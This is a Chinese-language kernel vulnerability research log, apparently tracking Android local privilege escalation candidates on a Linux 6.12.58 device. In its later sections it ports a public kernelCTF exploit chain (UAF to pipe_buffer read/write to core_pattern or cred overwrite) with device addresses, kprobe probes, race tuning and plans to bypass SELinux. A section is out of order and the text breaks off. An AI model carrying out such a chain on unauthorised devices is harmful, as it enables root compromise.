| 99314 | ALSA us122l mmap | 需 USB 音频设备，本机无 |
| 99512/99555 | media au0828/usbtv UAF | 需 USB 设备，本机无 |
| 99783 | net/9p/usbg UAF | 需 USB gadget/9p，配置与设备均无 |
| 99289-99792 一批 | ksmbd/smb/nfsd/ceph/xfs/ocfs2 | 需挂载/服务器角色，App/shell 无 |
| 23231/23272 等 | nf_tables/ipset/qdisc/bonding | 需 CAP_NET_ADMIN（§48） |
| 99460/99634/99603 等 | MPTCP/SCTP | CONFIG 未开 |

其余为 wifi/BT/RDMA/nvme/DRM 厂商、s390/PPC/x86 KVM、USB/ALSA/media
等无设备或平台项。

### 49.2 11 月公告复核

- Android 2026-11 公告 31 条内核 CVE：§17 的“已修/不可达/DoS”逐条
  结论复核无变化；64560 已适配；58829 代码在但路径死；其余入口被
  SELinux/配置挡住。
- Qualcomm 2026-11 公告：唯一本机相关的 CVE-2026-25285 已做行为级
  验证，HAL/TEE 两侧均拒绝，不可触发。

### 49.3 结论

近一周没有新的 App/shell 可达内核提权候选。下一观察窗口是
**12 月 Android 公告**、6.12.119+ 的新 stable CVE，以及新的
kernelCTF 6.12 LTS 提交；现有可继续方向仍是 ashmem（§47）。

## 50. 三站复查与 6.12.119+ 补充（2026-11-24）

### 50.1 三站 CVE-2026-99491 复查

- `vulners.com/cve/CVE-2026-99491`：返回 5.5KB JS/空壳页，无可用
  引用或利用信息；
- `cve.imfht.com/CVE-2026-99491`：仅站点自身 GitHub 链接；
- `app.opencve.io/cve/CVE-2026-99491`：确认描述与 stable 修复提交
  `1178927ffa54`、`4e1bf2f5fe28`、`d1dabfbcbc69`、`d7fba097f368`、
  `ddf09302779e`、`e106375d2e34`；与本地 99491 profile 的
  `1178927ffa54` 一致。**没有新的利用材料或 Android 端口**。

### 50.2 6.12.119 补充（1736 个提交；6.12.120 尚未发布，404）

按 App/shell 可达 + 内存破坏过滤后的三项：

| 修复 | 判定 |
|---|---|
| `6151d23e` netlink OOB bitmap（`__netlink_clear_multicast_users`） | 提交信息明确“两个溢出窗口都需要特权模块 (un)loading”；64 位需 unload/reload 碎片化 genl group ID。**App/shell 不可达** |
| `17907ee9` HID wacom `wacom_intuos_irq` NULL `pen_input` | 仅未知 report 调试路径 `dev_dbg(input->dev.parent)` 的 NULL 解引用；shell+UHID 可触发但是 **DoS**（panic_on_oops=1 会重启），无写原语；6.12.119 修复，本机未回移 |
| `a18c46fc` splice `tee()` 竞态返回 0 | 语义/正确性修复，非内存破坏 |

其余 119 新修复集中在 USB/ALSA/media/DRM/TIPC/hugetlb/nvme 等
设备或配置门控面；mptcp/SCTP、nf_tables/qdisc 等仍需配置或
CAP_NET_ADMIN。

### 50.3 结论

- 119+ 没有新的 App/shell 可达 LPE 候选；netlink OOB 需特权模块
  卸载，Wacom NULL 解引用仅 DoS。
- 下一窗口：12 月 Android 公告、6.12.120+、kernelCTF 6.12 LTS；
  现有可继续方向仍是 ashmem 源码级审计（§47）。

## 51. 三站复查寻找新 CVE（2026-11-24）

- **vulners.com**：CVE 页/API 均被 Cloudflare “Just a moment”
  拦截（5.5KB 空壳），无法检索。
- **cve.imfht.com**：服务端渲染，可检索。首页为 11-23 的非内核
  CVE；搜索 `linux` 返回 **19 条 Linux 内核 CVE（99786–99804，
  11-20 批次）**：
  - 99796–99804：io_uring（App ENOSYS / shell EPERM）；
  - 99793/99794：Bluetooth L2CAP（AF_BLUETOOTH EACCES）；
  - 99786：xfrm（需 CAP_NET_ADMIN）；
  - 99790：NFSD；99792：smb/server；99791：xfs scrub；
  - 99795：cxl/features；99787/99788：ACPI/CPPC；99789：block bio。
  逐条均不在 App/shell 可达面内。
- **app.opencve.io**：单 CVE 页可读（99491 的修复提交复核与本地
  profile 一致）；列表/搜索页需登录，`/api/cve` 返回 401，无法
  批量枚举新 CVE。
- 结论：三站没有发现新的 App/shell 可达 CVE；imfht 返回的批次与
  §49 已筛过的 11-20 Linux CNA 批次一致。

## 52. mainline 补充：TCP Fast Open accept request_sock UAF（2026-11-24）

三站未收录（尚未分配 CVE/未入库），来自 mainline 提交搜索：

- **`62754aad50d0`**（2026-11-11，`net-7.4-rc3`）
  "tcp: fix request_sock use-after-free during Fast Open accept()"，
  `Fixes: e3d95ad7da4f ("inet: avoid fastopen lock for regular accept()")`，
  `Cc: stable`。

### 52.1 本机脆弱性确认

- v6.12.58 `net/ipv4/inet_connection_sock.c:664 inet_csk_accept()`：
  `sk->sk_protocol == IPPROTO_TCP && tcp_rsk(req)->tfo_listener`
  （699 行）无锁检查，锁内再查一次（701 行）——与修复前源码一致；
- 6.12.117 / 6.12.119 changelog 中无 `fastopen/tfo_listener` 修复
  → **本机 6.12.58 受影响**，且 6.12.119 尚未回移；
- g142 构建与 6.12.58 源码一致，无需再推断。

### 52.2 原语

`reqsk_fastopen_remove()` 在持 `fastopenq.lock` 时清 `tfo_listener`
后读 `req->sk`；accept 并发观察到 tfo_listener 后跳过锁并放掉最后
引用 → request_sock 被释放。若该内存被新的 request_sock
（`req->sk == NULL`）复用，RST 路径把新 req 链到原 listener 的
`rskq_rst_tail`；新 req 释放后，下一次 append 通过 stale
`rskq_rst_tail` 写：

```text
fastopenq->rskq_rst_tail->dl_next = req;
```

即 request_sock UAF + 堆指针写（写入值是新 req 的地址，目标由
stale tail 决定）。

### 52.3 可达性与下一步

- 入口：TCP listener（`TCP_FASTOPEN`）+ TFO client；但服务端 TFO
  受全局 sysctl `net.ipv4.tcp_fastopen` 的 `TFO_SERVER_ENABLE`(2)
  门控（`tcp_fastopen.c:357-365`），`tfo_listener` 只在服务端 TFO
  请求路径设置（`tcp_fastopen.c:265`）。**本机默认值 = 1（仅
  client）**，root-only 可写；App/shell CapEff=0、
  `CONFIG_USER_NS=n`，无法创建 netns 改 sysctl。因此该 UAF
  **当前不可从 App/shell 触发**，只有 root 先
  `echo 3 > /proc/sys/net/ipv4/tcp_fastopen` 才能进入该路径；
- 本机 `kasan=off`，UAF 不会自动报告；`panic_on_oops=1` 只在真
  fault 时重启；
- 下一步（按无破坏优先）：
  1. 反汇编 g142 `inet_csk_accept`，确认 699/701 两处
     `tfo_listener` 检查；
  2. 写 TFO listener/client + accept 探针，kprobe
     `reqsk_fastopen_remove`/`inet_csk_accept` 观察窗口与 reqsk
     生命周期，不主动制造 UAF 写；
  3. 评估 request_sock 同 cache 回收与 `rskq_rst_tail` 的可控性，
     再决定是否做实际触发；
- **评估结论（2026-11-24）**：漏洞真实、6.12.58 未修复，但服务端
  TFO 被 `tcp_fastopen` 的 server 位门控；本机默认仅 client，App/
  shell 无法打开该位。它是 **root-gated** 的内存破坏问题，不是独立
  无特权 LPE 候选；保留给 root/系统侧验证或未来 sysctl 打开时的
  风险项。若做验证，必须先以 root 设 `tcp_fastopen=3`，再用 TFO
  accept 竞争 + kprobe 观察，且竞态窗口很小（上游复现需 mdelay）。

## 53. 三站继续搜索（2026-11-24）

- **vulners.com**：页面与 API 仍被 Cloudflare 拦，但公开
  `rss.xml` 可用（50 条）。筛 Linux/kernel 后为：SMBus block
  read/process call 用户缓冲区校验（CVE-2026-100374）、STM32
  SMBus OOB（102954）、USB host `usbh_req_setup` UAF（102953）、
  Agilex5 用户态寄存器（102951）、Intel SEDI I2C UAF（102949）等，
  均为其它 OS/驱动/SoC 项，不在本机 Linux/设备面；其余为
  WordPress/通用 NVD 条目。
- **cve.imfht.com**：分页可用；`linux` 第 2 页为 99766–99785
  （11-20 批次），与 §49 的 493 条覆盖一致；第 1 页 99786–99804
  已逐条排除。没有新编号。
- **app.opencve.io**：单 CVE 页可读；列表/搜索/API 需认证。
- 结论：三站继续搜索没有新增 App/shell 可达候选；本轮真正的增量
  仍是 mainline TCP Fast Open accept request_sock UAF（§52）。

## 54. imfht 10 月后全量抓取（2026-11-24）

- 方法：`cve.imfht.com` 的 `search?q=linux|kernel` 分页 1–40 抓取，
  按 CVE 去重、保留 `date >= 2026-10-01`。
- 结果：**1596 行，10 月后去重 941 条，报告未覆盖 894 条**；数据集
  落盘 `vendor-surface/imfht-oct-nov.tsv`（CVE/日期/标题）。
- 按“可达子系统 + 内存破坏关键词”过滤后 **21 条**，逐条判定：
  - 99800 io_uring（App ENOSYS / shell EPERM）；
  - 99783 9p/usbg、99449 gadgetfs、99555/99512 USB media、
    99314 ALSA USB、99326 HID lenovo（无设备/配置）；
  - 99772/99753 DRM（无对应驱动）、99473 KVM（无 /dev/kvm）；
  - 99703 hugetlb、99661 GUP（§24）、99617 `/dev/mem`（root）、
    99548 smb（挂载）；
  - **99138** `do_tcp_getsockopt(TCP_CC_INFO)` UAF：需 BPF
    struct_ops 拥塞控制，App 无 BPF → 不可达；
  - **99519** PM/EM netlink UAF：需并发 device unregister，非攻击者
    可控，实用价值低；
  - **99727** huge_memory PUD：需 device-DAX + MADV_GUARD，本机无
    DAX/THP → 不可达。
- 结论：10 月后全量信息已获取；**没有新的 App/shell 可控 LPE 候选**。

## 55. 未编号漏洞扩展（2026-11-24）

方法：GitHub commit 搜索 `torvalds/linux`（KASAN、slab-use-after-free、
use after free、out-of-bounds）+ `lore-kernel-org-archives/netdev.3`
补丁归档，时间 > 2026-10-01。

### 55.1 新发现：xarray UAF（未编号）

- `9378306c5d3d` "xarray: clear the new head's parent before freeing
  the old head"，`Fixes: 58d6ea3085f2`（远古 xarray），11-17/18 经
  mm-hotfixes 合入；
- `xas_shrink()` 先 `xa_node_free()`（call_rcu）释放旧 head，再清
  新 head 的 parent；无锁 walker（`xas_find`/`xas_next`/`xas_prev`
  跨节点边界时）可经 `xa_parent()` 爬回旧 head，宽限期后读到已释放
  内存 → **slab UAF read**；
- 6.12.119 changelog 未见该修复 → **本机 6.12.58 受影响**；
- 可达性：XArray 服务于 page cache/shmem/IDR 等，普通文件读写 +
  并发 store/erase（truncate/mmap）可驱动，但窗口极小（上游需注入
  delay 才复现），且是只读 UAF，没有写原语；
- 判定：**低优先级**；真实未编号核心 bug，不构成可用 LPE 线索。

### 55.2 其余未编号命中（均门控）

- netdev：flow_offload（tc/nftables，CAP_NET_ADMIN）、amt（net
  admin）、ipvs（CAP_NET_ADMIN）、e1000/fealnx（NIC 不存在）、
  cdc_ncm/USB serial/media（设备不存在）、rxrpc（配置未开）；
- bpf 推测执行 OOB、fib_trie 推测越界：无 BPF/属 Spectre 缓解，
  非本机内存破坏；
- crypto essiv UAF：AF_ALG off（`CONFIG_CRYPTO_USER=n`）；
- btrfs/nvme/nvmet：无挂载/设备；io_uring：seccomp 封；
- TFO accept UAF（§52）：真实但 root-gated。

### 55.3 结论

未编号扩展没有新的 App/shell 可控写原语；xarray UAF 作为低优先级
记录保留，TFO 仍为 root-gated。

## 56. xarray UAF 研究（2026-11-24）

### 56.1 本机代码确认

v6.12.58 `lib/xarray.c:438 xas_shrink()`：

```c
xas_update(xas, node);
xa_node_free(node);          /* call_rcu 释放旧节点 */
if (!xa_is_node(entry))
    break;
node = xa_to_node(entry);
node->parent = NULL;         /* 在释放之后才清 parent */
```

修复 `9378306c5d3d` 把 `xa_to_node(entry)->parent = NULL` 移到
`xa_node_free()` 之前；本机仍是旧顺序，**确认脆弱**。6.12.119
changelog 无该修复，厂商 6.12.58 构建也早于修复合入（11-17/18）。

### 56.2 竞争路径

- `xas_store()` 在树可收缩时调用 `xas_shrink()`（xarray.c:512）；
  它先把 `xa->xa_head` 发布为子节点 entry，再释放旧根节点；
- 无锁 walker `__xas_prev/__xas_next`、`xas_find()`、
  `xas_find_marked()` 在跨节点边界时调用 `xa_parent()`（1182/
  1221/1279/1355）；
- 此时子节点的 parent 仍指向旧根（直到 `xa_node_free` 之后才清），
  walker 加载新 head 后经 `xa_parent()` 爬回旧节点；RCU 宽限期过后
  旧节点已释放 → **slab UAF read**；
- 用户态触发面：page cache/shmem 的 `xas_store`（truncate、hole
  punch、页回收）与并发无锁 walk（readahead、find_get_entries、
  mincore 等）；上游复现需在 `xa_node_free()` 后注入 delay，说明
  窗口极窄。

### 56.3 原语与结论

- 漏洞是**只读 UAF**：walker 读取已释放 `xa_node` 的 parent/slots/
  shift/offset 等，可能把受控数据当作 entry 返回，造成进一步
  type-confuse/崩溃或信息面；没有直接的写原语；
- 无公开利用/编号；窗口需要极精确的 store/erase 与 walk 交错；
- 判定：真实、未修复、本机受影响，但**不构成实用 LPE 线索**；
  继续投入价值低于 ashmem 源码审计与 12 月公告。

## 57. xarray UAF 用户态压力测试（2026-11-24）

- 方法（App 域）：memfd 8 MiB；2 个写线程循环
  `pwrite` 页 → `fallocate(PUNCH_HOLE)` → `ftruncate(0/8MiB)`；
  4 个走线程循环 `pread`、`posix_fadvise(WILLNEED)`、
  `madvise(WILLNEED)`、`mincore`；持续 15 秒。
- 结果：`stress done`，无用户态崩溃；dmesg 无 xarray / xa_node /
  BUG / KASAN / use-after / oops / panic。
- 解释：KASAN 运行时关闭；窗口是 `xa_node_free()`（call_rcu）与
  `parent=NULL` 之间的几条指令加宽限期，上游复现需注入 delay；
  纯用户态压力不足以命中，未观测到 UAF。
- 相关符号确认存在：`xas_store`、`xas_find`、`__xas_next/prev`、
  `truncate_inode_pages_range`、`filemap_get_pages`；App 的
  memfd/truncate/punch/pread 路径确实会同时驱动 store 与 walk。
- 结论：路径可达，但不构成实用触发；与 §56 的低优先级判定一致。

### 47.4 边界探针（2026-11-24）

- 未 mmap 时 PIN/UNPIN 对 0/0、0/1、0x1000/0x1000、越界、
  0xffffffff/0xffffffff、0x80000000/0x80000000、0/0xffffffff
  等全部返回 EINVAL；PIN(NULL) 返回 EFAULT；
- 先 mmap（4 页）再 PIN {0, 16384} 返回 0，说明驱动的 PIN 以
  映射/Area 为前提；
- SET_SIZE 0/4K/64K 正常，GET_SIZE 与之一致；极端 size 未产生
  oops/warning，dmesg 无 ashmem 崩溃。

下一步应做“先 mmap 再 pin/unpin”的边界矩阵（offset+len 溢出、
跨 size、非页对齐、重叠/重复 pin、SET_SIZE 与 mmap 交错），并做
`Area`/`AshmemGuard` 的源码级审计。当前未发现可用原语。
  若继续投入 80521，需要新的、不经过镜像 kfree 和 DEBUG_LIST 的
  原语；否则建议把提权目标转向已有 arm64 写原语的 98260/99491 链。

## 58. kernelCTF 公开仓库扩大搜索：56661 重估（2026-11-24）

### 58.1 官方仓库与公开仓库现状

- google/security-research 的 kernelCTF 6.12 LTS 仍只有三个提交：
  `EK-56661_lts`、`CVE-2026-80521_lts`、`CVE-2025-40214_lts`；
  80521 之后没有新的 6.12 LTS 提交。
- 开放 PR #418（`CVE-2025-37964_lts`，目标 lts-6.12.96）修改
  `arch/x86/mm/tlb.c`，仅 x86，不适用于 arm64/g142。
- 近期更新的公开仓库：`ZZ2266/CVE-2026-99320`（rawv6/VRF，需
  CAP_NET_RAW/CAP_NET_ADMIN）、`itsmichiya/exploit-CVE-2026-64560`
  （已适配）、`Notselwyn/CVE-2024-1086`（nf_tables + userns，本机
  USER_NS=n）、kernelsnitch（侧信道）及若干实验/靶场仓库。
  未出现针对 6.12 arm64 的新利用。

### 58.2 CVE-2025-40214：代码脆弱但被 init_on_alloc 消除

- 6.9–6.17 受影响，修复 `60e6489f`；本机 v6.12.58
  `net/unix/garbage.c:140 unix_add_edge()` 只初始化 `index`/`out_degree`/
  `edges`/`scc_entry`，不写 `scc_index`，代码层面仍脆弱。
- 但 cmdline 无 `init_on_alloc=0`，且 `CONFIG_INIT_ON_ALLOC_DEFAULT_ON=y`
  → kmalloc 分配全部清零，`unix_vertex.scc_index` 恒为 0；该漏洞
  “复用非零 scc_index”的前提不成立。
- 官方 exploit 是 x86 专用：prefetch 时序 KASLR、`push rbx/pop rsp`
  栈迁移、`__init_begin` 放置伪造 skb、ROP 写 core_pattern；arm64
  无对应 gadget/布局。
- 判定：不可移植，且本机运行时实际已消除。

### 58.3 56661：旧“不可移植”结论作废

- 本机 v6.12.58 `net/unix/garbage.c:585-586` 仍是
  `WRITE_ONCE(gc_in_progress, true); queue_work(system_unbound_wq, ...)`，
  修复 `d82ba052`（6.12.95）不在，确认受影响。
- 2026-11-16 的 `g142-afunix-assessment.md` 依据的是本地 20,884 B 的
  `exploit.cc`（msg_msg + `skb->destructor` + dec_gadget），其结论
  （kCFI 阻断 destructor 劫持、CONFIG_SYSVIPC=n 阻断 msg_msg）只对
  该变体成立。
- 官方仓库同一 CVE 另有 `exploit/lts-6.12.93/exploit.cc`（37,408 B，
  已存 `kernelctf-56661-official/exploit_official.cc`），与
  `docs/exploit.md` 一致：gc_in_progress desync → MSG_PEEK+close →
  GC 清空存活 socket 接收队列 → skb UAF → scm_fp_list UAF →
  file UAF → pipe->bufs UAF → Unix socket fragment 回收 →
  pipe_buffer 伪造任意读写 → 扫描 core_pattern ctl_table。
  全程**不调用伪造函数指针**（伪造 pipe_buffer 的 ops 用泄漏的
  `anon_pipe_buf_ops` 真表），也不需要 msg_msg、xattr、keyctl、
  userns 或 UFFD。
- `afpeek` 已在真机 shell 域命中同一触发（第 9 次、gc_delay=10 µs，
  victim 接收队列被 GC 清空），说明第一阶段在原厂 6.12.58 可达。

### 58.4 g142 适配核对（全部通过）

| 假设 | g142 实测/静态值 | 结果 |
|---|---|---|
| KASAN/MTE | cmdline `kasan=off`（CONFIG_KASAN_HW_TAGS 编译但未启用） | UAF 不被当场捕获 |
| 结构随机化 | `CONFIG_RANDSTRUCT_NONE=y` | ctl_table 布局稳定 |
| struct page | BTF size=64 | 官方 0x40 步进正确 |
| pipe_buffer | BTF size=40；page@0/offset@8/len@12/ops@16/flags@24 | 一致 |
| scm_fp_list | BTF size=2064；count@0、fp@40、fp[251]@2048 | kmalloc-4k |
| SLUB freelist | `mm/slub.c:5423` offset=ALIGN_DOWN(4096/2,8)=2048 | 等于 fp[251]，官方只发 251 个 fd 正好避开 |
| kmalloc-cg | cmdline `cgroup.memory=nokmem`，无 kmalloc-cg-* | GFP_KERNEL_ACCOUNT 落 kmalloc-4k；victim/spray 同缓存，隔离性变弱 |
| pipe_inode_info | BTF size=184，`nr_accounted`@112；kmalloc-192 freelist@96 | Step 9 的 resize 写**不**破坏 freelist（比官方环境更安全） |
| core_pattern 表 | `0xffffffc082633dd8`：procname `0xffffffc0818f77f8`、data `0xffffffc082633cf8`、maxlen=0x80、mode=0x1a4、handler `0xffffffc08071c384` | 扫描 needle `80 00 00 00 a4 01` + 两个 0xffff 指针逐字节吻合 |
| anon_pipe_buf_ops | `0xffffffc0812fb7c8` | 泄漏 ops 可直接复用真表 |

### 58.5 剩余工作与风险

- 第二段竞争（`scm_fp_dup` vs `unix_destruct_scm`）尚未在 g142
  实测；需要 timerfd 风暴与延迟扫描，这是移植的主要不确定项。
- 无 kmalloc-cg 隔离，kmalloc-4k/kmalloc-192 与其他内核分配共享，
  groom 常数需按 g142 重调；`skbuff_head_cache` 为 order=1、
  32 obj/slab、object_size=248，与官方目标接近。
- 最后阶段：`/proc/sys/kernel/core_pattern` 即使 mode 改为 0666，
  SELinux 仍可能拒绝 shell 写；任意读写阶段可直接改 core_pattern
  数组（与 ctl_table 同页，偏移 0xcf8）或改 cred/selinux_state，
  不依赖 proc 写。
- `init_on_alloc=1` 不影响数据面（被释放的 scm_fp_list 内容保留到
  回收；喷吐方写入自己的 file 指针）。

### 58.6 结论

- 56661 由“不可移植”改判为**当前最强候选**：官方 6.12 LTS、
  shell 可达、无需 caps/userns、纯数据面、设备假设逐项验证通过，
  且第一段竞争已在真机命中。
- 40214 排除；80521 维持 §44 关闭结论。
- 下一步：建立独立的单一 CVE 私有仓库（Rust），先复刻
  gc desync + MSG_PEEK 触发与 scm_fp_dup 回收测试，再做
  pipe_buffer KRW 与 core_pattern/cred 收尾。

## 59. 56661 Rust 第一阶段复刻（2026-11-24）

- 新工程：`<workspace>/ek56661/`
  （MIT、纯 Rust、单一 CVE；无外部 crate）。
- stage 1 实现：1900 个 DGRAM socketpair 构成长 cycle，victim
  STREAM socketpair 入环，receiver 留在链尾；GC 线程（CPU0）
  `trigger_gc(); sched_yield()`，接收线程（CPU1）延迟 15 µs 触发
  第二个 GC，等 `gc_delay` 后 `recv_fd(receiver, MSG_PEEK)` 并
  close(receiver)，最后用 `recv(victim, MSG_PEEK|MSG_DONTWAIT)`
  判定接收队列是否被清空。
- 命中判定严格化：只接受 `EAGAIN`；宽松的 `recv<=0` 曾产生一次
  假阳性，已排除。
- 真机 shell 域（uid 2000，`u:r:shell:s0`）实测：
  - 30 次尝试内第 24 次命中，`gc_delay=5000`；
  - 另一轮第 26 次命中，`gc_delay=10000`；
  - 第三轮 30 次未命中；单次命中率约 1/15–1/30，
    100–300 次尝试可稳定命中。
- 这完成了 §58.6 的第一项，并确认 Rust 实现的 FIFO/定时/线程
  行为与 afpeek 一致。stage 2（`scm_fp_dup` vs
  `unix_destruct_scm`、251 pipe、timerfd 风暴）的算法与风险
  已写入工程 `PORT.md`：
  - 欠计数成立后进程退出会对欠计数 file 多做 `fput`，官方用
    `fork()+unshare(CLONE_FILES)` 持有引用避免；
  - 因此 stage 2 不能只做“跑完就退”的探针，需连同后续链一起；
  - 本机无 kmalloc-cg，reclaim 噪声更大；最后阶段需绕开
    SELinux 对 `/proc/sys/kernel/core_pattern` 的写限制。

## 60. 56661 stage 2：kprobe 定时、回收 CPU 与 pipe 限额（2026-11-24）

### 60.1 工程与实现进度

`<workspace>/ek56661/`：

- stage 1：已验证（§59）。
- stage 2：官方 251 pipe + 绝对定时（15 ms lead、200/700 个
  timerfd、4 µs 步进）已实现；race 命中条件为
  `purged && peek_count==251`。
- Steps 3–12（扩大 uaf pipe、关闭两端、16 KB Unix fragment
  回收、KRW pipe 的 order-2 bufs、伪造 pipe_buffer、泄漏
  `page`/`anon_pipe_buf_ops`）已实现，命中后在子进程中执行。
- 命中后子进程 **不退出**，setsid 并忽略 HUP/INT/TERM，持有全部
  fd，避免欠计数 file 在退出时被多余 `fput` 触发 panic。

多轮 sweep（`--num-dummy 1000`，gc 10–150 µs、dup 1–5 µs）的
race 命中（purged+peek251）：第 27、41、99、178、308、603 次
（不同 gc/dup 组合，随机性大）；每命中一次就留下一个 held 子进程。

### 60.2 kprobe 定时证据

tracefs 只有 nop tracer，但 `kprobe_events` 可用。建立：

```
p:unixdest251 unix_destruct_scm count=+0(+56(%x0)):s16
filter: count == 251
p:scmdup / r:scmdup_ret scm_fp_dup
```

其中 `sk_buff.cb`@40（BTF）、`unix_skb_parms.fp`@16，fpl 指针在
`skb+56`，`scm_fp_list.count`@0。必须先
`echo 0 > events/enable`，否则系统里已启用的
`kmem:kmem_cache_alloc` tracepoint 会瞬间覆盖 ring buffer。

400 次干净的共记录到 615 个 victim `scm_fp_dup` 区间：

- 只有 **1 个区间**内出现 251-fd skb 的 `unix_destruct_scm`：
  entry 后 262 µs、区间总长 311 µs；
- 该释放发生在 **CPU4** 的 kworker，而 `scm_fp_dup` 在 CPU1；
- 全部 251-fd 释放的 CPU 分布：CPU0 4、CPU1 86、CPU2 11、
  CPU3 23、CPU4 152、CPU5 97（包含退出时释放）；
- 其余释放在 `scm_fp_dup` 返回后约 3.9 ms（子进程退出/close
  清队列），不在 dup 窗口内。

`scm_fp_dup` 反汇编（`0xffffffc080ff08b0`）确认循环在每次迭代
`ldrsh [x20]` **重新读取原 fpl 的 count**，再读 `fp[i]`；
`kmemdup` 的大小用初始 count。因此回收对象若把 count 改成 1，
循环会安全地提前结束——1-fd reclaim fpl 不会导致 NULL 解引用
（但回收发生在 kmalloc 与写 fp 之间的极小窗口仍可能读到 0）。

### 60.3 失败点与 pipe 限额

命中后的 Steps 3–12 均以 diag 检查：

- 多次 `diag=0xf`：alias 是 pipe，Step 4/9/10 的
  `F_SETPIPE_SZ` 全部成功，但 Step 12 没找到与
  `krw_pipe->bufs` 共享的 spray socket——即未观察到欠计数后的
  页回收。
- 一次 `diag=0x1010101`：三个 `F_SETPIPE_SZ` 全部 **EPERM**。
  不是 UAF 问题：`fs/pipe.c` 的
  `too_many_pipe_buffers_soft()` 在用户 pipe 页数超
  `pipe-user-pages-soft`（默认 16384）时对非特权用户返回 EPERM。
  6 个 held 子进程各持有 251 个默认 pipe（约 4000 页），把 shell
  （uid 2000）的配额耗尽。
- 已用 root 把 `/proc/sys/fs/pipe-user-pages-soft` 从 16384
  临时提高到 131072（`hard=0`、`max=1048576`，均实测确认）。
  这是开发环境设置；重启恢复默认。单次 exploit 本身不会超默认
  配额，超限是“命中即持有”的探针累积造成的。

### 60.4 当前假设

1. 欠计数要求 reclaim fpl 在 **251-fd skb 被 GC 释放之后、循环
   下一次 count 重读之前**落到同一个 freed slot。
2. 释放发生在任意 CPU；SLUB per-CPU freelist/partial 使同 CPU
   分配更有利。已实现每个 CPU 一个 spray 线程（CPU0 由 gc 线程
   兼任，CPU1 空出给 recv，CPU2–7 另起；20 批 ×10 个 1-fd fpl，
   从 `peek_time` 起每 20 µs 一批），但 race 命中率明显下降、
   Step 12 仍未成功；需要更细的时机/密度调节。
3. 循环多数只有 3–18 µs（p50 18 µs），purge 往往落在循环之后；
   需要用更长/更密的 timerfd 风暴把循环拉长到数百 µs，同时让
   reclaim 批次覆盖释放时刻。
4. 需要一次 `free_pipe_info` kprobe（或等效手段）在命中的
   Step 7 上确认欠计数真的成立，以区分“回收未命中”与
   “回收命中但页链失败”。

### 60.5 设备状态与安全

- 当前有 7 个 held 子进程（孤儿、PPID 1、每进程约 1600–1800
  个 fd）。**不要 kill**：若其中存在欠计数 file，退出时会
  多余 fput，可能 panic；重启可一次性清除。
- `pipe-user-pages-soft` 已被 root 临时提高；重启后恢复。
- 设备未因本阶段实验 panic；panic_on_oops=1 仍生效。

### 60.6 下一步

1. 用 `p:freepipe free_pipe_info` + 命中子进程时间线确认 Step 7
   是否真的释放 uaf pipe（欠计数成立）。
2. 调大 timerfd 风暴（如 2000–3000 个、4 µs 步进）拉长
   `scm_fp_dup` 窗口；用更密的 per-CPU 小批次（如每 5 µs 一个）
   覆盖释放后的 count 重读窗口。
3. 若欠计数确认，再检查 Steps 7–12 的 order-2 页链：确认
   `pipe_set_size()` 释放的是被 spray 回收的 fragment，
   `krw_pipe->bufs` 落在同一页，且 Step 12 的 `'G'` 标记被
   真实 `pipe_buffer` 覆盖。
4. KRW 成功后再做 core_pattern 直写或 cred/SELinux 收尾；
   最终在干净设备（默认 pipe 限额、无 held 子进程）上验证。

## 61. 56661：fpl 真正释放点在 hitlist purge，不在 dup 窗口（2026-11-24）

### 61.1 干净设备上的复跑

重启后确认：无 held 进程、`pipe-user-pages-soft=16384`、
kprobe 已清空、`/data/local/tmp/ek56661*` 仍在。以 root 重新
建立 kprobe 并继续 stage 2。

新增的决定性探针（`scm_fp_dup+0x70`，循环每次重读 count 的
指令）：

```
p:scmdup    scm_fp_dup                       fpl=%x0
r:scmdup_ret scm_fp_dup
p:scmcount  scm_fp_dup+0x70  fpl=%x20 count=+0(%x20):s16 i=%x22:u32
filter: count < 251
p:unixdest251 unix_destruct_scm count=+0(+56(%x0)):s16
filter: count == 251
```

若 reclaim 成功，victim fpl 的 count 会在循环中从 251 变为 1，
`scmcount` 会记录 `count=1, i>0`；否则循环一直读 251。

### 61.2 关键发现：purged 判定 ≠ fpl 已释放

`__unix_gc()`（garbage.c）在持 `unix_gc_lock` 的 SCC walk 里把
死 socket 的 skb **摘下并放进 hitlist**，然后解锁；解锁之后才
`__skb_queue_purge(&hitlist)`，此时才调用
`unix_destruct_scm()`/`scm_destroy()` 真正释放 fpl。

因此：

- 驱动里的 `queue_purged(victim)`（recv MSG_PEEK 返回 EAGAIN）
  只说明接收队列已被摘空，**不说明 fpl 已释放**；
- fpl 的释放发生在解锁后的 hitlist purge，可能在 dup 结束很久
  之后；
- 只有当 purge 恰好落在 `scm_fp_dup` 的 get_file 循环期间，
  才有欠计数的机会。

### 61.3 实测时序（g142）

- 无 spray 基线（800 次尝试，命中于第 237 次，gc=35000/dup=4100）：
  473 个 victim dup 区间中，**0 个**包含 251-fd 释放；
  每个 dup 之后最近的 251-fd 释放在 2–8 ms 后（出口/退出释放）。
- 有 CPU4/5 spray（800 次，命中第 569 次，gc=75000/dup=4500）：
  1135 个区间中 **0 个**包含释放；0 个 `count<251` 的 victim
  循环事件——reclaim 一次也没改写到 victim fpl 的 count。
- 所有命中试验中 `scmcount` 的 569 个事件全部是
  `(count=1, i=0)`（attempt 内 receiver 的 1-fd dup），
  victim 的 251 循环从未出现 count 变化。
- dup 时长可被 700 个 timerfd 风暴拉到 0.1–2.8 ms，但 purge
  仍在 2–8 ms，处在窗口边缘之外。

### 61.4 与官方 exploit 的差异

官方 6.12.93 的时序隐含假设：解锁后的 hitlist purge 足够快
（约 50 µs 量级），能在 `scm_fp_dup` 的 timerfd 窗口内完成。
g142 上 hitlist 更大/调度更慢，purge 延后到 2–8 ms，导致我们
所有“purged”命中都没有欠计数。此前 trace 中 1/615 的
“区间内释放”是少数 purge 较快的例外，但那次也没有 reclaim。

### 61.5 新方向

要让 purge 进入 dup 窗口，有三条路：

1. **缩短 hitlist**：把 `num_dummy` 从 1000 降到 300/100，
   减少死 socket/skb 数量，使 purge 更接近解锁时刻；代价是
   victim/receiver 检查之间的竞争窗口变窄，gc_delay 需要更细
   的步进。
2. **拉长 dup**：把 recv timerfd 风暴从 700 增到 2000–3000
   （覆盖 8–12 ms），让 get_file 循环跨越 purge；同时 spray
   批次要覆盖同样长的时间窗（不能只在 380 µs 内）。
3. **延迟 dup 起点**：增大 `peek_delay`（当前固定 50 µs），
   让 recv_fds 更接近观测到的 purge 时间；但 purge 时间在
   2–8 ms 内抖动，固定延迟难以覆盖，需与长风暴结合。

### 61.6 设备状态

本轮干净启动后又产生 3 个 held 子进程（spray 命中第 341/569 次、
无 spray 基线第 237 次）。count 探针显示这些命中都没有
